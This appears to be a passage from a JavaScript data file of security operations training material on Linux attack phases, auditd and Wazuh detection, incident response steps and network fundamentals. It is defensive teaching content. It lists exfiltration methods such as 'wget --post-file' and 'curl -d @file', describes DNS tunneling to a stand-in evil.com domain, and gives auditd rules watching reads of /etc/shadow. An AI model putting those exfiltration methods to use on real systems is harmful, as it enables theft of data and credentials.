      realWorldExample: "Compromised web server has SSH key that accesses the database server (for deployments). Attacker copies the key, connects to DB server, dumps customer data. The web server's deployment convenience became the lateral movement path.",
      whyItMatters: "A single compromised server rarely contains the attacker's target data. Lateral movement is how they reach the crown jewels. Understanding these paths lets you predict and detect attacker movement.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "TA0008 — Lateral Movement (T1021.004 — SSH)" }
      ]
    },
    {
      topic: "Data exfiltration: DNS tunneling, encrypted channels",
      definition: "Data exfiltration is the attacker's endgame — extracting valuable data from the compromised environment. On Linux, exfiltration methods include direct file transfer (scp, rsync), DNS tunneling (encoding data in DNS queries), and encrypted channels (HTTPS, TLS tunnels).",
      keyPoints: [
        "Direct: scp, rsync, wget --post-file, curl -d @file",
        "DNS tunneling: Encoding data in DNS query names (slow but stealthy)",
        "HTTPS: Upload to cloud storage (hard to distinguish from legitimate)",
        "Staging: Data collected in /tmp before bulk exfiltration",
        "Detection: Volume anomalies, unusual DNS patterns, outbound connections"
      ],
      realWorldExample: "DNS monitoring shows server making 10,000 unique subdomain queries to d8f3.evil.com. Normal DNS: ~200 queries/day to common domains. This is DNS tunneling — data encoded in subdomain names, bypassing firewall rules that allow DNS.",
      whyItMatters: "Exfiltration is the point of maximum damage. Detecting it in progress can prevent data loss. Understanding the methods helps you build detection rules.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "TA0010 — Exfiltration (T1048, T1567)" }
      ]
    },
    {
      topic: "MITRE ATT&CK mapping for Linux techniques",
      definition: "MITRE ATT&CK provides a standardized taxonomy for categorizing attack techniques. For Linux, specific technique IDs map to each attack phase. Using ATT&CK ensures consistent classification across incidents and enables detection coverage analysis.",
      keyPoints: [
        "T1110: Brute Force (Initial Access)",
        "T1059.004: Unix Shell (Execution)",
        "T1053.003: Cron (Persistence)",
        "T1548.001: SUID/SGID Abuse (Privilege Escalation)",
        "T1070.002: Clear Linux or Mac System Logs (Defense Evasion)",
        "T1021.004: SSH (Lateral Movement)",
        "T1048: Exfiltration Over Alternative Protocol"
      ],
      realWorldExample: "Incident report maps the full kill chain: T1110.001 (SSH brute force) → T1059.004 (bash execution) → T1053.003 (cron persistence) → T1548.003 (sudo escalation) → T1070.002 (log clearing) → T1048.003 (DNS tunneling exfiltration). This mapping guides detection engineering for each phase.",
      whyItMatters: "ATT&CK mapping transforms ad-hoc incident notes into standardized, actionable intelligence. It enables: detection gap analysis, threat hunting prioritization, and consistent reporting across the SOC.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "Linux Matrix — all Linux-specific techniques" }
      ]
    }
  ],

  509: [
    {
      topic: "Linux Audit Framework (auditd) configuration",
      definition: "auditd is the Linux kernel's built-in auditing system. It captures system calls, file access, command execution, and user activity at the kernel level — making it impossible for user-space tools to evade. Properly configured auditd is the most powerful detection tool on Linux.",
      keyPoints: [
        "auditctl: Runtime rule management",
        "audit.rules: Persistent rules in /etc/audit/rules.d/",
        "-w /path -p permissions -k key_name: Watch file access",
        "-a always,exit -S syscall: Monitor specific system calls",
        "ausearch -k key_name: Query audit logs by rule key",
        "aureport: Generate summary reports from audit logs"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Auditd Security Rules',
        items: [
          '┌─────────────────────────────────────────────────────────────┐',
          '│  AUDITD SECURITY RULES                                     │',
          '├─────────────────────────────────────────────────────────────┤',
          '│  # Identity file monitoring                                │',
          '│  -w /etc/passwd -p wa -k identity                         │',
          '│  -w /etc/shadow -p rwa -k shadow_access                   │',
          '│  -w /etc/sudoers -p wa -k sudo_changes                    │',
          '│                                                             │',
          '│  # Privilege escalation detection                          │',
          '│  -a always,exit -F arch=b64 -S execve -C uid!=euid -k privesc│',
          '│                                                             │',
          '│  # Suspicious execution from /tmp                          │',
          '│  -w /tmp -p x -k tmp_execution                            │',
          '│  -w /dev/shm -p x -k shm_execution                       │',
          '└─────────────────────────────────────────────────────────────┘'
        ]
      },
      realWorldExample: "auditd rule: -w /etc/shadow -p r -k shadow_read. At 03:42, ausearch shows: type=SYSCALL pid=4892 uid=33(www-data) exe=/usr/bin/cat key=shadow_read. A web server process reading password hashes — confirmed compromise. Without auditd, this access would be invisible.",
      whyItMatters: "auditd captures activity at the kernel level — no user-space rootkit can hide from it. It's the most reliable detection mechanism on Linux.",
      frameworks: [
        { name: "CIS Benchmark", reference: "4.1 — Configure System Accounting (auditd)" },
        { name: "NIST SP 800-53", reference: "AU-2 — Audit Events" }
      ],
      operationalContext: {
        shiftRelevance: "Auditd alerts feed directly into SIEM for SOC visibility",
        analystAction: "Configure rules → Forward to SIEM → Build alerts → Investigate matches",
        escalationTrigger: "Auditd disabled on a production server = evidence destruction risk"
      }
    },
    {
      topic: "File integrity monitoring (AIDE, Tripwire concepts)",
      definition: "File Integrity Monitoring (FIM) detects unauthorized changes to critical system files. Tools like AIDE and Tripwire create a baseline hash database of system files and alert when files are modified, added, or deleted — catching attacker modifications that other tools miss.",
      keyPoints: [
        "Baseline: Hash database of all critical files (SHA-256)",
        "Detection: Compare current state against baseline — report changes",
        "Critical files to monitor: /etc/passwd, shadow, sudoers, ssh configs",
        "Binary monitoring: Detect trojaned system binaries (ls, ps, ss)",
        "AIDE: Open-source FIM, configured via /etc/aide/aide.conf"
      ],
      realWorldExample: "AIDE check reports: /usr/bin/ps has changed — hash mismatch against baseline. Investigation: attacker replaced ps with a modified version that hides their processes. Without FIM, you'd never see their processes because your investigation tool was compromised.",
      whyItMatters: "Attackers modify system binaries to hide their activity. If ps is trojaned, 'ps aux' shows nothing suspicious. FIM detects these modifications by comparing file hashes against known-good baselines."
    },
    {
      topic: "Intrusion detection with OSSEC/Wazuh",
      definition: "OSSEC (and its fork Wazuh) is an open-source host-based intrusion detection system (HIDS). It combines log analysis, file integrity monitoring, rootkit detection, and active response on Linux servers. It runs an agent on each server reporting to a central manager.",
      keyPoints: [
        "Log analysis: Pattern matching on syslog, auth.log, application logs",
        "File integrity: Built-in FIM with real-time detection",
        "Rootkit detection: Checks for known rootkit signatures",
        "Active response: Automatic IP blocking, account disabling",
        "Agent-based: Deployed on each server, reports to central manager"
      ],
      realWorldExample: "Wazuh detects: 847 SSH failed logins from single IP (Rule ID 5712). Active response triggers: iptables blocks the attacker IP automatically. Alert sent to SOC dashboard. Attack mitigated in 30 seconds with zero human intervention.",
      whyItMatters: "Automated detection and response at the host level catches attacks that network-based tools miss (encrypted traffic, local privilege escalation). Agent-based detection provides visibility inside the server."
    },
    {
      topic: "Fail2ban for automated brute force prevention",
      definition: "Fail2ban monitors log files for failed authentication attempts and automatically blocks offending IP addresses using iptables/nftables. It's the simplest and most effective defense against SSH brute force attacks on Linux servers.",
      keyPoints: [
        "Configuration: /etc/fail2ban/jail.local",
        "Monitors: auth.log for 'Failed password' patterns",
        "Action: iptables -I INPUT -s <IP> -j DROP",
        "Parameters: maxretry (attempts), bantime (block duration), findtime (window)",
        "Jail: Service-specific configuration (sshd, apache, nginx)"
      ],
      realWorldExample: "Fail2ban configured: maxretry=5, bantime=3600, findtime=600. Attacker sends 5 failed SSH attempts in 10 minutes → IP blocked for 1 hour. Before Fail2ban: 50,000 attempts/day. After: automated blocking, near-zero brute force noise.",
      whyItMatters: "Fail2ban eliminates brute force noise from your logs and SIEM. Without it, SSH brute force generates thousands of alerts daily, drowning real threats in noise."
    },
    {
      topic: "SELinux/AppArmor — mandatory access controls",
      definition: "SELinux (Red Hat) and AppArmor (Ubuntu/SUSE) provide Mandatory Access Controls (MAC) that restrict what processes can do beyond standard Unix permissions. Even root-owned processes are confined to their defined policy — limiting the damage from compromised services.",
      keyPoints: [
        "SELinux: Label-based access control (every file, process has a security context)",
        "AppArmor: Path-based access control (profiles define allowed paths/capabilities)",
        "Enforcing mode: Violations denied and logged",
        "Permissive mode: Violations logged but allowed (testing mode)",
        "Confinement: Even root-level exploits limited to policy-allowed actions"
      ],
      realWorldExample: "Web server compromised, attacker has www-data shell. Tries to read /etc/shadow: SELinux DENIED (httpd_t context cannot read shadow_t files). Tries to write to /etc/cron.d: SELinux DENIED. Even with a shell, the attacker is confined. MAC saved the server from full compromise.",
      whyItMatters: "MAC is the last defense line. When everything else fails — firewall bypassed, service exploited, shell obtained — SELinux/AppArmor limits the blast radius by confining the compromised process.",
      frameworks: [
        { name: "CIS Benchmark", reference: "1.6 — Mandatory Access Controls" },
        { name: "NIST SP 800-53", reference: "AC-3 — Access Enforcement" }
      ]
    },
    {
      topic: "Building custom detection rules",
      definition: "Detection engineering is the practice of creating custom rules that identify specific attack techniques in your environment. On Linux, detection rules combine auditd events, log patterns, and behavioral indicators to generate alerts that feed into the SOC queue.",
      keyPoints: [
        "Rule sources: auditd events, syslog patterns, process behavior",
        "Precision: Specific enough to avoid false positives",
        "Coverage: Map rules to MITRE ATT&CK techniques",
        "Testing: Validate against real attack scenarios",
        "Tuning: Adjust thresholds based on environment baseline"
      ],
      realWorldExample: "Detection rule: 'Alert when any process in /tmp or /dev/shm makes an outbound network connection.' Rationale: legitimate processes don't run from temp directories AND connect externally. False positive rate: near zero. Catches: reverse shells, C2, cryptominers.",
      whyItMatters: "Generic vendor detection rules miss environment-specific attacks. Custom rules tailored to your Linux infrastructure catch what generic signatures miss."
    },
    {
      topic: "Alert tuning and false positive management",
      definition: "Raw detection rules generate noise. Alert tuning refines rules to reduce false positives while maintaining detection coverage. Effective tuning requires understanding normal baseline behavior and creating exceptions for legitimate activity.",
      keyPoints: [
        "Baseline: Understand normal activity before creating rules",
        "Whitelist: Known-good processes, IPs, scheduled activities",
        "Threshold: Adjust trigger counts based on environment",
        "Suppress: Remove alerts for known-legitimate activity",
        "Review: Regular tuning cycles as environment changes"
      ],
      realWorldExample: "Auditd rule on /etc/shadow triggers 200 alerts/day. Investigation: all from legitimate password change tool running hourly. Tune: exclude events from UID of the password management service. Result: 200 false positives eliminated, real threats still detected.",
      whyItMatters: "Alert fatigue kills detection capability. If analysts see 500 false positives daily, they stop investigating — and the real attack hides in the noise. Tuning is as important as detection."
    }
  ],

  510: [
    {
      topic: "Linux incident response methodology",
      definition: "Linux IR follows a structured methodology: Detection → Triage → Evidence Collection → Containment → Analysis → Eradication → Recovery → Lessons Learned. Each phase has Linux-specific procedures, tools, and evidence sources that differ from Windows IR.",
      keyPoints: [
        "Detection: SIEM alert, IDS alert, anomaly detection",
        "Triage: Determine scope and severity quickly",
        "Evidence: Volatile first (memory → processes → connections → disk)",
        "Containment: Network isolation without evidence destruction",
        "Analysis: Timeline reconstruction from multiple log sources",
        "Eradication: Remove all persistence mechanisms",
        "Recovery: Rebuild or restore from known-good state"
      ],
      visualExample: {
        type: 'flow',
        title: 'Linux IR Workflow',
        items: [
          '🔴 ALERT RECEIVED → Triage (severity + scope)',
          '↓ COLLECT: ps aux, ss -tnp, /proc data (volatile first)',
          '↓ CONTAIN: Firewall block C2, isolate if needed',
          '↓ ANALYZE: auth.log + syslog + app logs → timeline',
          '↓ ERADICATE: Kill processes, remove persistence, close holes',
          '↓ RECOVER: Patch vuln, restore from backup, verify clean',
          '↓ REPORT: CERT-In 6h deadline, internal documentation',
          '→ LESSONS LEARNED → Update detection rules → Harden'
        ]
      },
      realWorldExample: "03:00 SIEM alert: outbound C2 from PROD-WEB-04. Triage: critical production server. Collect: memory dump + process list + connections. Contain: block C2 IP at firewall. Analyze: auth.log shows SSH brute force compromise at 02:31. Eradicate: remove backdoor, cron persistence, UID 0 account. Recover: patch SSH config, rotate credentials. Report: CERT-In filed by 08:30.",
      whyItMatters: "Structured IR methodology prevents panic-driven mistakes. Without structure, analysts reboot servers (destroying evidence), miss persistence (attacker returns), or skip reporting (compliance violation).",
      frameworks: [
        { name: "NIST SP 800-61", reference: "Computer Security Incident Handling Guide" },
        { name: "CERT-In 2022", reference: "6-hour reporting requirement" }
      ],
      operationalContext: {
        shiftRelevance: "IR methodology is the foundation of every incident you handle",
        analystAction: "Follow the phases in order — don't skip evidence collection for containment",
        escalationTrigger: "Production server compromise = immediate IR activation + L2/L3 involvement"
      }
    },
    {
      topic: "Live evidence collection: volatile data first",
      definition: "The order of evidence collection matters critically. Volatile data (memory, running processes, network connections) disappears on reboot. Non-volatile data (disk, log files) persists. Always collect volatile data first — you can image the disk later, but you can't recover killed processes.",
      keyPoints: [
        "Order of volatility: Memory → Processes → Connections → Logged-in users → Disk",
        "Memory: /proc/kcore, memory dump tools (LiME)",
        "Processes: ps aux, /proc/[PID]/ for detailed info",
        "Connections: ss -tnp, /proc/net/tcp for raw socket data",
        "Never reboot before collecting volatile evidence"
      ],
      realWorldExample: "Analyst reboots compromised server 'to stop the attack.' All volatile evidence destroyed: active C2 connection (only evidence of attacker IP), running malware process (deleted from disk), memory-resident payload (never written to disk). Investigation crippled by a 10-second decision.",
      whyItMatters: "Volatile evidence is often the ONLY evidence of sophisticated attacks. Fileless malware exists only in memory. Deleted-binary processes exist only in /proc. Reboot = evidence destruction."
    },
    {
      topic: "Memory analysis fundamentals",
      definition: "Memory forensics examines the contents of RAM to find evidence invisible on disk: running malware, decrypted data, network connections, injected code, and hidden processes. On Linux, memory can be acquired via /proc/kcore or tools like LiME (Linux Memory Extractor).",
      keyPoints: [
        "LiME: Loadable kernel module for memory acquisition",
        "Volatility3: Open-source memory analysis framework",
        "Evidence in memory: Running processes, network sockets, encryption keys",
        "Fileless malware: Only exists in memory — no disk artifacts",
        "/proc/kcore: Pseudo-file representing physical memory (requires root)"
      ],
      realWorldExample: "Disk forensics finds no malware files. Memory analysis with Volatility reveals: injected shellcode in apache2 process, decrypted C2 communications, and the attacker's SSH session keys. Memory held the evidence that disk analysis missed entirely.",
      whyItMatters: "Advanced attackers avoid writing to disk. Their tools run in memory, their payloads are injected into legitimate processes, and their C2 is encrypted. Memory forensics is the only way to find them."
    },
    {
      topic: "Disk forensics: file carving, deleted file recovery",
      definition: "Disk forensics examines the filesystem for evidence: deleted files, modified timestamps, hidden directories, and file metadata. Linux ext4 filesystem retains deleted file data until overwritten, enabling recovery of attacker tools, exfiltrated data, and removed evidence.",
      keyPoints: [
        "Image first: dd or dc3dd to create forensic disk image",
        "Work on copies: Never analyze the original disk",
        "Deleted files: debugfs for ext4 recovery of deleted inodes",
        "File carving: foremost/scalpel to recover files by signature",
        "Timeline: find with -mtime/-atime for modification analysis"
      ],
      realWorldExample: "Attacker deleted their backdoor binary from /tmp. debugfs shows the deleted inode with original filename and timestamps. File recovered, submitted for malware analysis. The deletion that was supposed to cover tracks became evidence.",
      whyItMatters: "Deletion doesn't mean destruction on Linux. Forensic tools recover deleted files, revealing tools, data, and artifacts the attacker tried to hide."
    },
    {
      topic: "Timeline analysis: building the attack narrative",
      definition: "Timeline analysis combines evidence from multiple sources (auth.log, syslog, application logs, filesystem timestamps, audit logs) into a single chronological reconstruction of the attack. This narrative answers: what happened, when, how, and with what impact.",
      keyPoints: [
        "Combine: auth.log + syslog + app logs + filesystem times",
        "Normalize: Convert all timestamps to single timezone",
        "Correlate: Link events across sources by time proximity",
        "Gaps: Missing log entries may indicate log tampering",
        "Output: Detailed timeline for incident report and CERT-In filing"
      ],
      realWorldExample: "Timeline reconstruction:\n02:14 - SSH brute force begins (auth.log)\n02:31 - Successful login as 'ubuntu' (auth.log)\n02:32 - wget malicious payload (syslog)\n02:33 - Payload executed (syslog + auditd)\n02:35 - Cron persistence added (cron.log + filesystem)\n02:38 - /etc/shadow read (auditd)\n02:42 - Outbound C2 established (network logs)\nComplete attack narrative in 28 minutes.",
      whyItMatters: "Timelines transform scattered evidence into a coherent story. They're required for incident reports, CERT-In filings, and management briefings. A well-built timeline can also reveal attack techniques you wouldn't find examining individual log sources."
    },
    {
      topic: "Containment strategies: isolation, service shutdown",
      definition: "Containment stops the attack from spreading while preserving evidence. On Linux, containment options range from surgical (firewall rules blocking specific IPs) to broad (network isolation). The chosen strategy must balance stopping the attack against preserving evidence and minimizing business impact.",
      keyPoints: [
        "Firewall block: iptables -I INPUT -s attacker_IP -j DROP (surgical)",
        "Network isolation: VLAN change or switch port disable (moderate)",
        "Service stop: systemctl stop <compromised_service> (targeted)",
        "Full isolation: Network cable disconnect (maximum, destroys connection state)",
        "NEVER: Reboot, shutdown, or wipe before evidence collection"
      ],
      realWorldExample: "Server actively exfiltrating data. Options: 1) Reboot (destroys evidence), 2) Unplug network (loses connection state), 3) Firewall block C2 IP (stops exfil, preserves everything). Correct choice: firewall block. Surgical containment preserves maximum evidence.",
      whyItMatters: "Wrong containment destroys evidence. Right containment stops the attack AND preserves investigation artifacts. The choice you make in the first 60 seconds determines the quality of the entire investigation."
    },
    {
      topic: "Recovery and lessons learned",
      definition: "Recovery restores the compromised system to a known-good state. On Linux, this means: patching the exploited vulnerability, removing all persistence, rotating all credentials, rebuilding if necessary, and verifying the system is clean. Lessons learned feed back into detection and prevention improvements.",
      keyPoints: [
        "Patch: Fix the vulnerability that enabled initial access",
        "Remove persistence: ALL cron, systemd, SSH keys, accounts",
        "Rotate credentials: All passwords, SSH keys, API tokens",
        "Rebuild vs clean: Severity determines approach",
        "Verify: Full audit scan before returning to production",
        "Lessons learned: Update detection rules, hardening standards"
      ],
      realWorldExample: "Recovery checklist:\n✅ SSH brute force vuln: Enforce key-only auth\n✅ Backdoor: Removed UID 0 account + SUID binary\n✅ Persistence: Removed cron job + systemd service\n✅ Credentials: Rotated all SSH keys + DB passwords\n✅ Detection: Added auditd rules for /etc/shadow and /tmp execution\n✅ CIS benchmark: Score improved from 36% to 89%",
      whyItMatters: "Without proper recovery, the same attack succeeds again. Without lessons learned, the same detection gaps persist. Recovery and lessons learned close the loop on incident response."
    },
    {
      topic: "CERT-In reporting for Linux incidents",
      definition: "CERT-In (Indian Computer Emergency Response Team) mandates reporting specific cyber incidents within 6 hours of detection. For Linux server compromises, the report must include: incident type, affected systems, timeline, impact assessment, containment actions, and remediation status.",
      keyPoints: [
        "6-hour deadline from moment of detection",
        "Reportable: Server compromise, data breach, malware, unauthorized access",
        "Required info: Affected systems, timeline, scope, response actions",
        "Evidence: Preserve all logs and forensic data for 180 days",
        "SOC responsibility: Recognize reportable events and escalate to compliance"
      ],
      realWorldExample: "03:00 - Alert detected. 03:15 - Confirmed compromise. CERT-In clock starts. 08:30 - Report filed (5h 15m — within deadline). Report includes: attack vector (SSH brute force), affected server (PROD-WEB-04), data at risk (customer PII), containment (firewall block), remediation (in progress).",
      whyItMatters: "Missing the 6-hour CERT-In deadline has regulatory consequences. SOC analysts must recognize reportable incidents immediately and ensure compliance teams are notified. Your investigation notes become the basis of the official report.",
      frameworks: [
        { name: "CERT-In 2022", reference: "Mandatory 6-hour incident reporting" },
        { name: "DPDP Act 2023", reference: "72-hour breach notification for personal data" },
        { name: "IT Act 2000", reference: "Legal framework for cyber incidents" }
      ],
      operationalContext: {
        shiftRelevance: "Immediately flag any confirmed compromise for CERT-In assessment",
        analystAction: "Confirm incident → Notify compliance team → Document timeline → Preserve evidence",
        escalationTrigger: "Any confirmed server compromise involving data = mandatory CERT-In + DPDP assessment"
      }
    }
  ],

  // ================================================================
  // CCNA ENTERPRISE NETWORKING - Modules 101-115
  // Operational networking from a SOC integration perspective
  // ================================================================

  // Module 101: Network Architecture & OSI Model
  101: [
    {
      topic: "Enterprise network architecture overview",
      definition: "Enterprise networks are layered architectures designed for performance, redundancy, and security segmentation. The three-tier model (Access → Distribution → Core) governs how traffic flows from endpoints through aggregation points to the backbone. Every SOC analyst must understand this hierarchy because alert context depends on where in the architecture an event originated.",
      keyPoints: [
        "Access layer: User-facing switch ports, VoIP phones, printers, IoT",
        "Distribution layer: Policy enforcement, inter-VLAN routing, ACLs",
        "Core layer: High-speed backbone, no packet filtering, pure forwarding",
        "Collapsed core: SMB networks merge distribution + core into one tier",
        "DMZ: Isolated segment for public-facing servers between two firewalls"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Enterprise Three-Tier Architecture',
        items: [
          "┌─────────────────────────────────────────────┐",
          "│              INTERNET / WAN                  │",
          "├─────────────────────────────────────────────┤",
          "│  ┌─────────┐     ┌─────────┐               │",
          "│  │ FW-EXT  │────▶│   DMZ   │──▶ Web/Mail   │",
          "│  └────┬────┘     └─────────┘               │",
          "│       │                                     │",
          "│  ┌────▼──────────────────────┐              │",
          "│  │     CORE SWITCHES (L3)    │ ◀── Backbone │",
          "│  └────┬──────────┬──────────┘              │",
          "│       │          │                          │",
          "│  ┌────▼────┐ ┌──▼──────┐                   │",
          "│  │ DISTRIB │ │ DISTRIB │ ◀── Policy/ACL    │",
          "│  └────┬────┘ └────┬────┘                   │",
          "│       │           │                         │",
          "│  ┌────▼────┐ ┌────▼────┐                   │",
          "│  │ ACCESS  │ │ ACCESS  │ ◀── User ports    │",
          "│  └─────────┘ └─────────┘                   │",
          "└─────────────────────────────────────────────┘"
        ]
      },
      realWorldExample: "SIEM alert shows suspicious traffic from 10.20.5.100 to an external IP on port 443. Knowing the architecture: 10.20.x.x = Finance VLAN at the access layer. Distribution switch logs confirm the traffic passed ACLs. Core switch shows it reached the firewall. Now you know this is real outbound traffic from a Finance workstation, not spoofed.",
      whyItMatters: "Without understanding network architecture, you cannot determine if an alert is from a server, a user endpoint, or a network device. Architecture knowledge turns raw IP addresses into business context.",
      fiveW1H: {
        what: "A hierarchical design model (Access → Distribution → Core) that organizes enterprise networks into functional layers. Each layer has specific roles: Access connects users, Distribution enforces policies, Core provides high-speed backbone. Variations include collapsed core (SMB) and spine-leaf (data center).",
        why: "Every alert you triage includes source and destination IPs. Without understanding where these IPs sit in the architecture, you cannot assess business impact. A compromised access-layer workstation is different from a compromised core router — the architecture tells you the blast radius.",
        who: "Network architects design the topology. NOC teams maintain it. SOC L1 analysts use architecture diagrams during every investigation to map alert data to physical/logical location. L2/L3 analysts assess lateral movement paths through the architecture.",
        when: "Architecture context is needed within the first 30 seconds of every alert triage. Before classifying severity, you must know: Is this from the DMZ? Server VLAN? User access layer? Guest network? The answer determines your entire response path.",
        where: "Architecture documentation lives in: network topology diagrams, IPAM (IP Address Management) tools, CMDB (Configuration Management Database), and SOC runbooks. SIEM should have asset context enrichment that maps IPs to architecture zones.",
        how: "Step 1: Read source/destination IPs from alert. Step 2: Look up IPs in IPAM or asset inventory. Step 3: Map to architecture layer (access/distribution/core/DMZ). Step 4: Assess criticality based on zone. Step 5: Check if traffic direction is expected for that zone. Step 6: Factor architecture context into severity classification."
      },
      frameworks: [
        { name: "Cisco", reference: "Three-tier hierarchical network design" },
        { name: "NIST SP 800-41", reference: "Guidelines on Firewalls and Firewall Policy" }
      ],
      domainIntegration: {
        soc: "Architecture layer determines alert priority — core/distribution events are higher severity than access layer",
        grc: "Network architecture documentation required for ISO 27001 A.13 and PCI DSS network segmentation audits",
        dataSecurity: "Data flow maps depend on architecture — sensitive data crossing architecture boundaries triggers DLP controls",
        iam: "Architecture zones define trust boundaries — administrative access is restricted by architecture layer"
      },
      operationalContext: {
        shiftRelevance: "Every alert you triage requires knowing WHERE in the network the event occurred",
        analystAction: "Map source/destination IPs to network zones before classifying alert severity",
        escalationTrigger: "Traffic crossing from user VLAN to server VLAN on non-standard ports"
      }
    },
    {
      topic: "OSI model as a troubleshooting tool",
      definition: "The OSI model is not academic theory — it is a systematic troubleshooting framework. When a SOC analyst receives a connectivity complaint or investigates an attack, they work through layers to isolate the problem: Is the cable connected (L1)? Is the MAC learning (L2)? Is there a route (L3)? Is the port open (L4)? Each layer eliminates variables.",
      keyPoints: [
        "Layer 1 (Physical): Cables, transceivers, link lights — check first",
        "Layer 2 (Data Link): MAC addresses, VLANs, STP — switch-level visibility",
        "Layer 3 (Network): IP addresses, routing tables, ACLs — router-level decisions",
        "Layer 4 (Transport): TCP/UDP ports, connection states, firewalls",
        "Layer 7 (Application): HTTP, DNS, SMTP — protocol-specific issues",
        "Bottom-up approach: Start at L1, work up until problem found"
      ],
      realWorldExample: "User reports 'internet is down'. L1: Link light is green ✓. L2: Switch port in correct VLAN ✓. L3: ping default gateway — timeout ✗. Problem isolated to L3. Check routing table: default route missing after a switch replacement. Fix: Re-add static route.",
      whyItMatters: "Random troubleshooting wastes time and misses root causes. OSI-based isolation is systematic, repeatable, and defensible — exactly how SOC investigation works too.",
      frameworks: [
        { name: "ISO/IEC 7498", reference: "OSI Reference Model" },
        { name: "CompTIA Network+", reference: "N10-009 Troubleshooting methodology" }
      ]
    },
    {
      topic: "TCP/IP protocol suite",
      definition: "TCP/IP is the actual protocol stack running on every enterprise network. Unlike the 7-layer OSI model (used for conceptual troubleshooting), TCP/IP has 4 practical layers: Network Access, Internet, Transport, and Application. SOC analysts see TCP/IP every day in packet captures, firewall logs, and SIEM events.",
      keyPoints: [
        "Network Access: Ethernet frames, MAC addresses, ARP",
        "Internet: IP addressing, ICMP, routing decisions",
        "Transport: TCP (reliable) and UDP (fast) port-based communication",
        "Application: HTTP, DNS, SMTP, SSH — user-facing protocols",
        "Every firewall log = source IP:port → destination IP:port (L3+L4)"
      ],
      realWorldExample: "Firewall log: DENY TCP 10.50.3.22:49152 → 203.0.113.50:4444. Translation: Internal host (L3: 10.50.3.22) attempted a TCP connection (L4: ephemeral port → port 4444) to an external IP. Port 4444 = Metasploit default. This is a potential reverse shell callback.",
      whyItMatters: "Every security tool you use speaks TCP/IP. Packet captures, flow data, IDS alerts, and firewall rules all reference TCP/IP concepts. Without this foundation, security logs are meaningless strings."
    },
    {
      topic: "Encapsulation and de-encapsulation",
      definition: "As data travels down the OSI stack, each layer wraps the previous layer's data unit with its own header (and sometimes trailer). This process — encapsulation — creates PDUs: Data → Segment → Packet → Frame → Bits. At the receiving end, each layer strips its header. Understanding this reveals why a single user action generates multiple log entries across different devices.",
      keyPoints: [
        "Application data → Transport adds TCP/UDP header (Segment)",
        "Segment → Network adds IP header (Packet)",
        "Packet → Data Link adds Ethernet header + trailer (Frame)",
        "Each device on the path reads only its relevant layer header",
        "Routers strip L2 frame, read L3 packet, re-encapsulate with new L2 frame"
      ],
      realWorldExample: "A web request from your browser creates: HTTP request (L7) → TCP segment with port 443 (L4) → IP packet with destination server IP (L3) → Ethernet frame with gateway MAC (L2). The firewall logs the L3/L4 info, the switch logs the L2 info, and the web proxy logs the L7 URL.",
      whyItMatters: "Different security tools capture different layers. A firewall sees L3-L4. A proxy sees L7. IDS sees everything. Understanding encapsulation tells you which tool has the evidence you need."
    },
    {
      topic: "Network device types and their roles",
      definition: "Enterprise networks use specialized devices at each layer. Switches (L2) forward frames within VLANs. Routers (L3) forward packets between networks. Firewalls (L3-L7) enforce security policies. Load balancers distribute traffic. Each device generates logs that SOC analysts consume daily.",
      keyPoints: [
        "Switch: L2 forwarding, MAC learning, VLAN enforcement, port security",
        "Router: L3 forwarding, routing protocols, ACLs, NAT",
        "Firewall: Stateful inspection, rule-based allow/deny, logging",
        "Load balancer: Distributes traffic, can obscure true source IPs",
        "IDS/IPS: Inspects traffic for attack signatures, generates alerts",
        "Wireless controller: Manages APs, enforces wireless security"
      ],
      realWorldExample: "Alert: IDS detects SQL injection attempt. Source IP in IDS log = load balancer IP (not the real attacker). You need to check load balancer X-Forwarded-For header to find the actual source. Knowing device roles prevents misattribution.",
      whyItMatters: "When you triage an alert, you must know which device generated it and what that device can see. Switch logs show L2 info, firewall logs show L3-L4 decisions, proxy logs show L7 URLs."
    },
    {
      topic: "Physical vs logical topology",
      definition: "Physical topology is how cables and devices are physically arranged. Logical topology is how traffic actually flows. These can differ significantly — a physically star-wired network can logically behave as a ring (Token Ring) or bus. In enterprise networks with VLANs, the logical topology is far more important for security analysis than physical layout.",
      keyPoints: [
        "Physical: Star (most common), mesh (data centers), ring (legacy)",
        "Logical: Defined by VLANs, routing, and traffic flow policies",
        "A single physical switch can host 50+ logical networks (VLANs)",
        "Network diagrams should show both physical and logical views",
        "SOC analysts primarily work with logical topology for investigations"
      ],
      realWorldExample: "Two servers on the same physical switch rack can be in completely different VLANs with firewall-enforced separation. Physical proximity doesn't mean network adjacency. An attacker on VLAN 10 cannot reach VLAN 20 without crossing the firewall — even if both plug into the same switch.",
      whyItMatters: "Logical topology determines what an attacker can reach after initial compromise. Understanding it is essential for assessing blast radius and planning containment."
    }
  ],

  // Module 102: IP Addressing & Subnetting
  102: [
    {
      topic: "IPv4 addressing fundamentals",
      definition: "Every device on an IP network has a unique 32-bit address expressed as four octets (e.g., 192.168.1.100). SOC analysts encounter IP addresses in every log line, every alert, every investigation. Instantly recognizing whether an IP is internal (RFC 1918), external, multicast, or loopback is a baseline skill — not optional knowledge.",
      keyPoints: [
        "32-bit address = 4 octets (0-255 each)",
        "RFC 1918 private ranges: 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16",
        "127.0.0.0/8 = loopback (localhost), never appears on the wire",
        "169.254.0.0/16 = APIPA (link-local), indicates DHCP failure",
        "224.0.0.0/4 = multicast, used by routing protocols and streaming"
      ],
      fiveW1H: {
        what: "A 32-bit numerical label assigned to every device participating in an IP network. Composed of four octets separated by dots (dotted-decimal notation). Each octet ranges 0–255, giving a total address space of ~4.3 billion unique addresses. Divided into a network portion (identifies the subnet) and a host portion (identifies the device within that subnet).",
        why: "Without IP addresses, no device can be identified, no packet can be routed, and no log can be attributed. Every firewall rule, every SIEM correlation, every threat intel IOC, and every incident report references IP addresses. Misreading an IP range means misclassifying an alert — internal lateral movement misidentified as external C2 traffic, or vice versa.",
        who: "Network engineers assign and manage IP addressing schemes. Firewall admins write rules using IP ranges. SOC L1 analysts triage alerts by source/destination IP classification. Threat intel teams publish malicious IP IOCs. GRC auditors verify that segmentation policies match compliance requirements.",
        when: "IP classification happens in the first 5 seconds of every alert triage. Before reading any other field — severity, event type, signature — you identify: Is the source internal or external? Is the destination a critical server subnet or a user VLAN?",
